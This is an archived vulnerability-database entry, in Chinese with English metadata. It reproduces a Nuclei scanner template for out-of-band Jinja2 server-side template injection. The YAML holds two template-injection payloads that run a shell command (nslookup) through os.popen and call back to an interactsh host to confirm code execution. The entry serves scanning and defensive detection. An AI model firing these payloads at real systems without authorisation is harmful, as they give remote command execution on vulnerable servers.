---
title: 'jinja2-oob: Jinja2 - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Jinja2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/jinja2-oob.yaml
biupoc_url: https://poc.biu.life/ti/GmmpnE07LsNMZ7SANlt9qNXcjjUO8hqLMjjThz5yQboHyqiAEFXoLR9WIvGZGPZD5HRQ1A7KA6b8RhDQ7RGUsAbkKs1nyS0
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/jinja2-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://x.com/DhiyaneshDK/status/1881983157412774248
---

# jinja2-oob: Jinja2 - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GmmpnE07LsNMZ7SANlt9qNXcjjUO8hqLMjjThz5yQboHyqiAEFXoLR9WIvGZGPZD5HRQ1A7KA6b8RhDQ7RGUsAbkKs1nyS0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jinja2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: jinja2-oob

info:
  name: Jinja2 - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK,ritikchaddha
  severity: high
  reference:
    - https://pypi.org/project/Jinja2/
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "{{self.__init__.__globals__.__builtins__.__import__('os').popen('nslookup+-type=SRV+{{interactsh-url}}').read()}}"
        - "{{ cycler.__init__.__globals__.os.popen('nslookup+-type=SRV+{{interactsh-url}}').read() }}"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a00473045022100e4455c7a4339740d674b6f59246f0a36069d2d3609cf3ee0ee4b4cc32a714c1402207190c306e14b6418adbaa991defce48c765a58b66d4cf0ace79524bb647006f5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jinja2-oob-jinja2-out-of-band-template-injection.yaml`](../../pocs/2025/2025_jinja2-oob-jinja2-out-of-band-template-injection.yaml)


## 参考链接

- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/jinja2-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://x.com/DhiyaneshDK/status/1881983157412774248
